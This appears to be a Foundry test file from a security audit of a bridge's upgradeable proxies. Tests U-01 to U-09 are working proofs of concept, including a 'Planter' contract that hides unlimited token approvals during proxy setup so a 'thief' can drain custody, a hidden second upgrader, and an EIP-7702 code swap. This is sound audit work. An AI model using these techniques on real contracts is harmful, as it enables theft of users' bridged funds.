// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "../Base.t.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
bytes32 constant INIT_SLOT = 0xf0c57e16840df040f15088dc2f81fe391c3923bec73e23a9662efc9c229c6a00; // OpenZeppelin Initializable, ERC-7201
bytes32 constant GUARD_SLOT = 0x9b779b17422d0df92223018b32b4d1fa46e071723d6817e2486d003becc55f00; // ReentrancyGuard, ERC-7201

/// What a dishonest deployer passes to BridgeProxy instead of the released code. Its one call runs inside the proxy's
/// constructor: it does the official setup, leaves token approvals behind, and puts the released code in its own place.
contract Planter {
    address immutable official;
    address immutable thief;
    bytes32 immutable part;
    IERC20 immutable a;
    IERC20 immutable b;

    constructor(address official_, address thief_, bytes32 part_, IERC20 a_, IERC20 b_) {
        (official, thief, part, a, b) = (official_, thief_, part_, a_, b_);
    }

    function bridgePart() external view returns (bytes32) {
        return part;
    }

    function plant(bytes calldata officialInit) external {
        (bool ok,) = official.delegatecall(officialInit);
        require(ok, "init");
        a.approve(thief, type(uint256).max);
        if (address(b) != address(0)) b.approve(thief, type(uint256).max);
        address code = official;
        assembly {
            sstore(IMPL_SLOT, code)
        }
    }
}

contract BrokenMinter is Upgradable {
    function bridgePart() external pure override returns (bytes32) {
        return "minter";
    }
}

contract BrokenHubA is Upgradable {
    function bridgePart() external pure override returns (bytes32) {
        return "hub";
    }
}

/// Three releases in a row. Each needs its own step once.
contract HubTwo is SvmBridgeHub {
    uint256 public limitTwo;

    function onUpgrade() external virtual override reinitializer(2) {
        limitTwo = 100;
    }
}

contract HubThree is SvmBridgeHub {
    uint256 public limitTwo;
    uint256 public limitThree;

    function onUpgrade() external virtual override reinitializer(3) {
        limitThree = 200;
    }
}

contract UpgradeAuditTest is BaseTest {
    address constant A0 = address(0);
    address thief = makeAddr("thief");

    function codeOf(address target) internal view returns (address) {
        return BridgeProxy(payable(target)).currentCode();
    }

    function carryExternal(uint256 n) external {
        carry(n);
    }

    function applyLocal(uint256 n) internal {
        vm.prank(vals[0].signer);
        hub.applyVote(n);
    }

    function applyRemote() internal {
        vm.prank(messenger);
        minter.applyUpgrade();
    }

    // ------------------------------------------------------------------------------------------------ U-01

    /// deployAll() again, but the deployer sets custody up through its own contract.
    function deployPlanted() internal {
        sbd = new MockToken("SBD", "SBD", 18);
        sherpa = new MockToken("Sherpa", "SHERPA", 18);
        address hubAddr = vm.computeCreateAddress(address(this), vm.getNonce(address(this)) + 14);
        uint256 far = vm.getNonce(bscDeployer());
        T.Token[] memory list = firstTokens();
        address[] memory a = new address[](3);
        uint256[] memory caps = new uint256[](3);
        uint256[] memory limits = new uint256[](3);
        for (uint256 i; i < 3; ++i) {
            (a[i], caps[i], limits[i]) = (list[i].token, list[i].cap, list[i].dailyLimit);
        }
        address official = address(new SvmBridgeCustody());
        address planter = address(new Planter(official, thief, "custody", sherpa, sbd));
        custody = SvmBridgeCustody(
            proxy(
                planter,
                hubAddr,
                GOV,
                abi.encodeCall(
                    Planter.plant,
                    (abi.encodeCall(SvmBridgeCustody.init, (hubAddr, GOV, uint256(48 hours), a, caps, limits)))
                )
            )
        );
        tokens = newTokens(hubAddr, custody, vm.computeCreateAddress(bscDeployer(), far + 2), list);
        book = newFees(hubAddr, treasury, bridgeFeeBps, messengerFee);
        sets = SvmBridgeSets(
            proxy(address(new SvmBridgeSets()), hubAddr, GOV, abi.encodeCall(SvmBridgeSets.init, (hubAddr, 14_400)))
        );
        rpcs = newRpcs(hubAddr, rpcList());
        votes = SvmBridgeVotes(
            proxy(
                address(new SvmBridgeVotes()),
                hubAddr,
                GOV,
                abi.encodeCall(SvmBridgeVotes.init, (hubAddr, custody, sets, rpcs, tokens, 48 hours, 48 hours))
            )
        );
        hub = SvmBridgeHub(
            proxy(
                address(new SvmBridgeHub()),
                A0,
                GOV,
                abi.encodeCall(SvmBridgeHub.init, (hubConfig(vm.computeCreateAddress(bscDeployer(), far + 3))))
            )
        );
        assertEq(address(hub), hubAddr);
    }

    /// U-01. Every address runs the released code, every setting is right, the hub accepts the helpers, and still the
    /// deployer can take all SHERPA and SBD out of custody.
    function test_U01_deployerPlantsApprovalsBehindTheReleasedCode() public {
        deployPlanted();
        for (uint256 i; i < vals.length; ++i) {
            registerKey(i);
        }
        vm.prank(vals[0].signer);
        hub.start();
        deployMinter();
        sbd.mint(alice, 100 * ONE);
        sherpa.mint(alice, 1_000_000 * ONE);
        joinMessenger(0);

        // What validators can compare: the proxy's code (its immutables included), the code behind it, and the settings.
        address[] memory a = new address[](3);
        uint256[] memory l = new uint256[](3);
        (a[1], a[2]) = (address(sbd), address(sherpa));
        SvmBridgeCustody honest = newCustody(address(hub), 48 hours, a, l, l);
        assertEq(address(custody).codehash, address(honest).codehash, "same proxy");
        assertEq(codeOf(address(custody)).codehash, codeOf(address(honest)).codehash, "same code");
        assertEq(vm.load(address(custody), INIT_SLOT), vm.load(address(honest), INIT_SLOT), "same init state");
        assertEq(custody.controller(), address(hub));
        assertEq(custody.gov(), GOV);
        assertEq(custody.tokenOf(2), address(sherpa));

        sendOut(T.SHERPA, bob, 400_000 * ONE);
        sendOut(T.SBD, bob, 40 * ONE);
        vm.startPrank(thief);
        sherpa.transferFrom(address(custody), thief, 400_000 * ONE);
        sbd.transferFrom(address(custody), thief, 40 * ONE);
        vm.stopPrank();
        assertEq(sherpa.balanceOf(thief), 400_000 * ONE);
        assertEq(custody.locked(T.SHERPA), 400_000 * ONE); // the books still say it's there
        assertEq(sherpa.balanceOf(address(custody)), 0);
        assertEq(wSHERPA.totalSupply(), 400_000 * ONE); // unbacked
    }

    /// U-01, BNB. The same for the vault and any token that may be listed one day.
    function test_U01_sameForTheVault() public {
        MockToken usdt = new MockToken("Tether USD", "USDT", 18);
        address official = address(new BridgeVault());
        address planter = address(new Planter(official, thief, "vault", usdt, IERC20(A0)));
        address v = proxy(
            planter, address(this), A0, abi.encodeCall(Planter.plant, (abi.encodeCall(BridgeVault.init, (address(this)))))
        );
        address honest = proxy(official, address(this), A0, abi.encodeCall(BridgeVault.init, (address(this))));
        assertEq(v.codehash, honest.codehash);
        assertEq(codeOf(v), official);
        usdt.mint(alice, 100);
        vm.prank(alice);
        usdt.approve(v, 100);
        BridgeVault(v).lock(address(usdt), alice, 100);
        vm.prank(thief);
        usdt.transferFrom(v, thief, 100);
        assertEq(usdt.balanceOf(thief), 100);
    }

    /// U-01, simpler variant: a second upgrader baked into the proxy. No getter names it.
    function test_U01_hiddenSecondUpgraderOnBnb() public {
        address official = address(new BridgeVault());
        address v = proxy(official, address(minter), thief, abi.encodeCall(BridgeVault.init, (address(minter))));
        assertEq(codeOf(v), official);
        assertTrue(v.codehash != address(vault).codehash); // only this shows it, and nothing publishes or checks it
        address evil = address(new BridgeVault());
        vm.prank(thief);
        BridgeProxy(payable(v)).upgradeCode(evil); // no vote, no wait
        assertEq(codeOf(v), evil);
    }

    // ------------------------------------------------------------------------------------------------ U-02

    /// U-02. A faulty release of the hub can be repaired (gov); the same mistake on BNB is final.
    function test_U02_brokenMinterCantBeRepaired() public {
        MockToken usdt = new MockToken("Tether USD", "USDT", 18);
        usdt.mint(alice, 1_000 * ONE);
        uint32 id = addToken(T.Token(REMOTE, address(usdt), 18, "Tether USD", "USDT", 1_000 * ONE, 500 * ONE, ONE));
        vm.startPrank(alice);
        usdt.approve(address(vault), 1_000 * ONE);
        minter.depositTokens(id, 300 * ONE, bob);
        vm.stopPrank();
        sendOut(T.STEEM, bob, 100 * ONE);
        address good = codeOf(address(minter));

        upgradeRemote(address(minter), address(new BrokenMinter()), who(0, 1, 2)); // nothing on chain objects

        // Every way back goes through the broken contract.
        uint256 n = vote(T.UPGRADE_REMOTE, address(minter), uint160(good), who(0, 1, 2, 3));
        vm.expectRevert();
        this.carryExternal(n);
        address[6] memory anyone = [GOV, address(vault), address(hub), messenger, bscDeployer(), vals[0].signer];
        for (uint256 i; i < anyone.length; ++i) {
            assertFalse(BridgeProxy(payable(address(minter))).mayUpgrade(anyone[i]));
            assertFalse(BridgeProxy(payable(address(vault))).mayUpgrade(anyone[i]));
        }
        assertEq(usdt.balanceOf(address(vault)), 300 * ONE); // for good
        vm.expectRevert();
        vm.prank(bob);
        minter.returnTokens(T.STEEM, ONE, bob);
        assertEq(wSTEEM.minter(), address(minter));
    }

    // ------------------------------------------------------------------------------------------------ U-03

    /// U-03. "Cancel" is a vote for the code in use. If it passes a moment after the upgrade took effect, it isn't a
    /// cancel any more: it's an upgrade back to the old code, on storage the new code has already changed.
    function test_U03_lateCancelRollsBack_SteemVM() public {
        address old = codeOf(address(hub));
        uint256 up = vote(T.UPGRADE_LOCAL, address(hub), uint160(address(new HubTwo())), who(0, 1, 2));
        vm.warp(block.timestamp + 48 hours - 1 minutes);
        uint256 stop = vote(T.UPGRADE_LOCAL, address(hub), uint160(old), who(0, 1)); // "only stops an upgrade that waits"
        vm.warp(block.timestamp + 1 minutes);
        applyLocal(up);
        assertEq(HubTwo(address(hub)).limitTwo(), 100);
        signOne(stop, 2); // the last signature arrives a block later
        assertGt(votes.action(stop).passedAt, 0);
        vm.warp(block.timestamp + 48 hours);
        applyLocal(stop); // any validator; the oracles do it by themselves
        assertEq(codeOf(address(hub)), old, "rolled back");

        // And the release can't be used again: its step already ran.
        uint256 again = vote(T.UPGRADE_LOCAL, address(hub), uint160(address(new HubTwo())), who(0, 1, 2));
        vm.warp(block.timestamp + 48 hours);
        vm.expectRevert(bytes4(keccak256("InvalidInitialization()")));
        vm.prank(vals[0].signer);
        hub.applyVote(again);
    }

    /// U-03 on BNB, where the cancel even passed in time on SteemVM and only its transaction came second.
    function test_U03_lateCancelRollsBack_BNB() public {
        address old = codeOf(address(minter));
        address next = address(new BridgeMinter());
        carry(vote(T.UPGRADE_REMOTE, address(minter), uint160(next), who(0, 1, 2)));
        vm.warp(block.timestamp + 48 hours - 6);
        uint256 stop = vote(T.UPGRADE_REMOTE, address(minter), uint160(old), who(0, 1, 2));
        vm.warp(block.timestamp + 6);
        applyRemote(); // somebody else's turn, on time
        carry(stop);
        assertEq(codeOf(address(minter)), next);
        (,, uint64 readyAt, address code) = minter.nextUpgrade();
        assertGt(readyAt, 0);
        assertEq(code, old);
        vm.warp(block.timestamp + 48 hours);
        applyRemote();
        assertEq(codeOf(address(minter)), old, "rolled back");
    }

    // ------------------------------------------------------------------------------------------------ U-04

    /// U-04. A repair proposed after the pause passed on SteemVM but before it reached BNB is dead there, yet stays
    /// open here for 21 days, so the same code can't be proposed again.
    function test_U04_repairProposedBeforeThePauseReachesBnb() public {
        uint256 p = vote(T.PAUSE, A0, 0, who(0, 1, 2));
        vm.warp(block.timestamp + 6);
        address fix = address(new BridgeMinter());
        uint256 n = vote(T.UPGRADE_REMOTE, address(minter), uint160(fix), who(0, 1, 2));
        vm.warp(block.timestamp + 6);
        carry(p);
        vm.expectRevert(BridgeMinter.Expired.selector);
        this.carryExternal(n);
        vm.warp(block.timestamp + 20 days);
        assertTrue(votes.isOpen(n));
        vm.expectRevert(SvmBridgeVotes.AlreadyDone.selector);
        vm.prank(vals[0].signer);
        votes.propose(T.UPGRADE_REMOTE, address(minter), uint160(fix));
        // The way around: put the same code at another address.
        uint256 m = vote(T.UPGRADE_REMOTE, address(minter), uint160(address(new BridgeMinter())), who(0, 1, 2));
        carry(m);
    }

    // ------------------------------------------------------------------------------------------------ U-05

    /// U-05. Minter and vault can't be upgraded together: the second vote silently drops the first, and SteemVM records
    /// both as carried.
    function test_U05_secondBnbUpgradeDropsTheFirst() public {
        address m2 = address(new BridgeMinter());
        address v2 = address(new BridgeVault());
        uint256 a = vote(T.UPGRADE_REMOTE, address(minter), uint160(m2), who(0, 1, 2));
        uint256 b = vote(T.UPGRADE_REMOTE, address(vault), uint160(v2), who(0, 1, 2));
        carry(a);
        carry(b);
        confirmAction(a, messenger, who(0, 1, 2));
        confirmAction(b, messenger, who(0, 1, 2));
        vm.warp(block.timestamp + 48 hours);
        applyRemote();
        assertTrue(codeOf(address(vault)) == v2 && codeOf(address(minter)) != m2);
        assertTrue(votes.action(a).carried); // looks done on SteemVM
        vm.expectRevert(BridgeMinter.NotReady.selector);
        this.applyExternal();
        // "cancel" for one contract also drops what waits for the other.
        carry(vote(T.UPGRADE_REMOTE, address(minter), uint160(address(new BridgeMinter())), who(0, 1, 2)));
        carry(vote(T.UPGRADE_REMOTE, address(vault), uint160(v2), who(0, 1, 2)));
        (,, uint64 readyAt,) = minter.nextUpgrade();
        assertEq(readyAt, 0);
    }

    function applyExternal() external {
        applyRemote();
    }

    // ------------------------------------------------------------------------------------------------ U-06

    /// U-06. A release that is skipped leaves its step undone, and nothing notices (as with Ronin in 2024).
    function test_U06_skippedReleaseLeavesItsStepUndone() public {
        upgradeLocal(address(hub), address(new HubThree()), who(0, 1, 2));
        assertEq(HubThree(address(hub)).limitThree(), 200);
        assertEq(HubThree(address(hub)).limitTwo(), 0); // meant to be 100
        // It can't be repaired by going through the skipped one.
        uint256 n = vote(T.UPGRADE_LOCAL, address(hub), uint160(address(new HubTwo())), who(0, 1, 2));
        vm.warp(block.timestamp + 48 hours);
        vm.expectRevert(bytes4(keccak256("InvalidInitialization()")));
        vm.prank(vals[0].signer);
        hub.applyVote(n);
    }

    /// U-06. On a new deployment of a later release, only `init` runs. Its `onUpgrade` stays open to anyone.
    function test_U06_onUpgradeIsOpenAfterAFreshDeployment() public {
        SvmBridgeHub x = SvmBridgeHub(
            proxy(address(new HubTwo()), A0, GOV, "") // set up later here only because the helpers belong to another hub
        );
        assertEq(HubTwo(address(x)).limitTwo(), 0);
        vm.prank(thief);
        HubTwo(address(x)).onUpgrade();
        assertEq(HubTwo(address(x)).limitTwo(), 100);
        // Having moved the version to 2, it also closes `init` for good.
        SvmBridgeHub.Config memory c = hubConfig(address(minter));
        vm.expectRevert(bytes4(keccak256("InvalidInitialization()")));
        x.init(c);
    }

    // ------------------------------------------------------------------------------------------------ U-08

    /// U-08. The published hash covers the code, not how it got there. Without its constructor, the bare code can be set
    /// up by anyone. That changes nothing for the proxy, and it can't be destroyed.
    function test_U08_releasedCodeWithoutItsConstructor() public {
        bytes memory run = address(new BridgeVault()).code;
        bytes memory deploy = abi.encodePacked(hex"61", uint16(run.length), hex"80600a5f395ff3", run);
        address bare;
        assembly {
            bare := create(0, add(deploy, 32), mload(deploy))
        }
        assertEq(sha256(bare.code), sha256(run));
        upgradeRemote(address(vault), bare, who(0, 1, 2));
        vm.prank(thief);
        BridgeVault(bare).init(thief); // works
        assertEq(BridgeVault(bare).controller(), thief);
        assertEq(vault.controller(), address(minter)); // no effect
        vm.expectRevert(bytes4(keccak256("InvalidInitialization()")));
        vm.prank(thief);
        vault.init(thief);
        sendOut(T.STEEM, bob, 10 * ONE);
    }

    // ------------------------------------------------------------------------------------------------ U-09

    /// U-09. An account whose key can change its code at any time (EIP-7702) passes `acceptsCode`. Needs Prague.
    /// forge-config: default.evm_version = "prague"
    function test_U09_delegatedAccountAcceptedAsCode() public {
        (address eoa, uint256 pk) = makeAddrAndKey("eoa");
        address good = address(new BridgeVault());
        vm.signAndAttachDelegation(good, pk);
        (bool ok,) = eoa.call(""); // carries the authorisation
        ok;
        assertEq(eoa.code.length, 23);
        assertTrue(BridgeProxy(payable(address(vault))).acceptsCode(eoa));
        upgradeRemote(address(vault), eoa, who(0, 1, 2));
        assertEq(vault.controller(), address(minter));
        // The key's owner points it somewhere else. No vote, no wait.
        vm.signAndAttachDelegation(address(new TakeAll()), pk);
        (ok,) = eoa.call("");
        assertEq(TakeAll(address(vault)).hello(), "mine");
    }

    // ------------------------------------------------------------------------------------------------ no finding

    /// A proxy given as code, even the contract itself, passes `acceptsCode`, but the upgrade then reverts and nothing
    /// changes.
    function test_ok_proxyAsCodeFails() public {
        address old = codeOf(address(hub));
        assertTrue(BridgeProxy(payable(address(hub))).acceptsCode(address(hub)));
        uint256 n = vote(T.UPGRADE_LOCAL, address(hub), uint160(address(hub)), who(0, 1, 2));
        vm.warp(block.timestamp + 48 hours);
        vm.prank(vals[0].signer);
        (bool ok,) = address(hub).call{gas: 16_000_000}(abi.encodeCall(SvmBridgeHub.applyVote, (n)));
        assertFalse(ok);
        assertEq(codeOf(address(hub)), old);
        assertFalse(hub.paused());
    }

    /// Precompiles, plain accounts and WrappedToken are refused by the proxy itself.
    function test_ok_noCodeRefused() public view {
        BridgeProxy p = BridgeProxy(payable(address(hub)));
        for (uint160 i; i < 20; ++i) {
            assertFalse(p.acceptsCode(address(i)));
        }
        assertFalse(p.acceptsCode(address(0x900)) || p.acceptsCode(address(0x902)) || p.acceptsCode(alice));
        assertFalse(p.acceptsCode(address(wSTEEM)) || p.acceptsCode(address(custody)));
    }

    /// The fixed slots are far from the contracts' own, and the guard works although its constructor never ran in the proxy.
    function test_ok_slots() public {
        assertEq(uint256(vm.load(address(custody), INIT_SLOT)), 1);
        assertEq(uint256(vm.load(codeOf(address(custody)), INIT_SLOT)), type(uint64).max);
        assertEq(uint256(vm.load(address(sets), GUARD_SLOT)), 0);
        outSteem(alice, bob, 10 * ONE, 0);
        assertEq(uint256(vm.load(address(custody), GUARD_SLOT)), 1);
        assertEq(uint256(vm.load(address(hub), GUARD_SLOT)), 1);
        assertEq(address(uint160(uint256(vm.load(address(custody), IMPL_SLOT)))), codeOf(address(custody)));
    }

    /// Coins sent straight to a proxy bounce, as without one.
    function test_ok_noStrayCoins() public {
        address[3] memory p = [address(hub), address(custody), address(minter)];
        vm.startPrank(alice);
        for (uint256 i; i < 3; ++i) {
            (bool ok,) = p[i].call{value: 1}("");
            assertFalse(ok);
        }
        vm.stopPrank();
    }

    /// Votes about upgrades of the contracts that take part in the vote itself.
    function test_ok_votesReplacesItself() public {
        address next = address(new SvmBridgeVotes());
        uint256 n = upgradeLocal(address(votes), next, who(0, 1, 2));
        assertTrue(votes.action(n).applied);
        vm.expectRevert(SvmBridgeVotes.AlreadyDone.selector);
        vm.prank(vals[0].signer);
        hub.applyVote(n);
        vote(T.PAUSE, A0, 0, who(0, 1, 2));
        assertTrue(hub.paused());
    }
}

contract TakeAll {
    function hello() external pure returns (string memory) {
        return "mine";
    }
}
